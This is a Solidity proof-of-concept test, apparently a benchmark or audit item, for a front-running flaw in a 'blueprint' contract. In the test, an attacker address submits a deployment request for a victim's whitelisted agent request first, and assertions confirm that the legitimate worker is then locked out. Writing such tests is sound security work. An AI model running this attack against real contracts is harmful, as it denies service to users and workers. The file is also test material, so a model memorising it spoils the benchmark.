// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract SimpleNFT_213_L04_r1 {
    mapping(uint256 => address) public ownerOf;

    function mint(address to, uint256 id) external {
        ownerOf[id] = to;
    }
}

contract Exploit_213_L04_r1 is ExhibitHarness {
    SimpleNFT_213_L04_r1 internal nft;

    function _setupUser(address user, uint256 tokenId) internal {
        nft.mint(user, tokenId);
        blueprint.addWhitelistAddress(user);
    }

    function _createWhitelistRequest(
        address user,
        bytes32 pid,
        uint256 tokenId,
        string memory proposal,
        string memory url
    ) internal returns (bytes32 req) {
        vm.prank(user);
        req = blueprint.createAgentWithWhitelistUsers(pid, proposal, address(0), url, tokenId);
    }

    function _probeSubmit(address worker, bytes32 pid, bytes32 req) internal returns (bool) {
        bytes memory data = abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid, req);
        vm.prank(worker);
        return _probe("submitDeploymentRequest", address(blueprint), data);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0x1111);
        address victim2 = address(0x2222);
        address attacker = address(0xA77AC);
        address legitWorker = address(0xB0B);
        address legitWorker2 = address(0xB0B2);

        _victim(victim);
        _attacker(attacker);

        nft = new SimpleNFT_213_L04_r1();
        blueprint.setNFTContractAddress(address(nft));

        _setupUser(victim, 1);
        _setupUser(victim2, 2);

        bytes32 pid1 = bytes32(uint256(0x1001));
        bytes32 pid2 = bytes32(uint256(0x1002));

        bytes32 req1 = _createWhitelistRequest(victim, pid1, 1, "proposal1", "https://server1");
        bytes32 req2 = _createWhitelistRequest(victim2, pid2, 2, "proposal2", "https://server2");

        bool okBefore = _probeSubmit(legitWorker, pid2, req2);
        assertTrue(okBefore, "before probe failed");

        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pid1, req1);

        bool okAfter = _probeSubmit(legitWorker2, pid1, req1);
        assertFalse(okAfter, "after probe succeeded");
    }
}
